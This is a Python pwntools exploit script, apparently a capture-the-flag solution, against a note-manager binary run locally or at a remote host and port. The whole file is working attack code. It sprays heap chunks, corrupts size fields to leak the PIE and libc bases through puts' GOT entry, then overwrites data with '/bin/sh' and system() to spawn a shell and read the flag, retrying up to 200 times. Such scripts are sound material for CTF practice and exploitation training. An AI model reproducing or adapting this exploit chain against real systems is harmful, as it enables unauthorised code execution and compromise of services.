#!/usr/bin/env python3
from pwn import *
context.terminal = ['tmux', 'splitw', '-h']
context.arch = 'amd64'

def GOLD_TEXT(x): return f'\x1b[33m{x}\x1b[0m'

EXE = './main'

def payload(lo: int, host: str = '', port: int = 0) -> int:
    if lo:
        t = process(EXE)
        if lo & 2:
            gdb.attach(t)
    else:
        t = remote(host, port)

    elf = ELF(EXE)
    libc = elf.libc

    line = t.recvline()
    if b'Blocked' in line:
        t.close()
        return 4
    t.unrecv(line)

    def create(idx: int, sz: int, buf: bytes):
        t.sendlineafter(b'enter option', b'0')
        t.sendlineafter(b'index', str(idx).encode())
        t.sendlineafter(b'read len', str(sz).encode())
        t.sendafter(b'content', buf)

    def reader(idx: int, fetch: bool = True) -> bytes:
        t.sendlineafter(b'enter option', b'2')
        t.sendlineafter(b'index', str(idx).encode())
        if fetch:
            t.recvuntil(b'content:\n')
            return t.recvuntil(b'options:', drop=True)

    def edit(idx: int, buf: bytes):
        t.sendlineafter(b'enter option', b'3')
        t.sendlineafter(b'index', str(idx).encode())
        t.sendafter(b'content', buf)

    LOOP = 24
    SMALL = 1 << 63

    for i in range(LOOP):
        create(i, 0x20, b'a')
    for i in range(LOOP, 2 * LOOP):
        create(i, 0x100, b'a')

    for i in range(LOOP):
        edit(i, p64(SMALL | 0x20).rjust(0x100))

    for i in range(LOOP, 2 * LOOP):
        buf = reader(i)
        if buf[1:4] != b'\0' * 3:
            break
    else:
        t.close()
        return 1  # no collision

    pie_base = u64(buf[8:16]) - 0x1220
    elf.address = pie_base
    success(GOLD_TEXT(f'Leak pie_base  @ LARGE {i:2d}: {pie_base:#x}'))

    edit(i, flat(elf.got['puts'], elf.plt['puts']))
    create(3 * LOOP, 0x120, b'a')

    for k in range(LOOP):
        edit(k, p64(0x100).rjust(0x100))
        buf = reader(i)
        if len(buf) == 0:
            return 2  # small chunk overlapped
        if buf[6] == 10:
            break

    libc_base = u64(buf[:6] + b'\0\0') - libc.symbols['puts']
    success(GOLD_TEXT(f'Leak libc_base @ SMALL {k:2d}: {libc_base:#x}'))
    libc.address = libc_base

    create(256, 0x120, b'a')
    edit(k, b'a' * 0xf8 + flat(0x200, next(libc.search(b'/bin/sh')), libc.symbols['system']))
    reader(i, False)
    t.sendline(b'cat flag')
    t.recvuntil(b'flag{')
    flag = b'flag{' + t.recvuntil(b'}')
    success(f'Flag is: {flag.decode()}')
    t.close()
    return 0


if __name__ == '__main__':
    # 本地：python exp.py       远程：python exp.py HOST PORT
    import sys
    if len(sys.argv) > 2:
        payload(0, sys.argv[1], int(sys.argv[2]))
    else:
        for attempt in range(200):
            r = payload(1)
            if r == 0:
                break
            log.info(f'attempt {attempt} failed (code={r}), retry...')
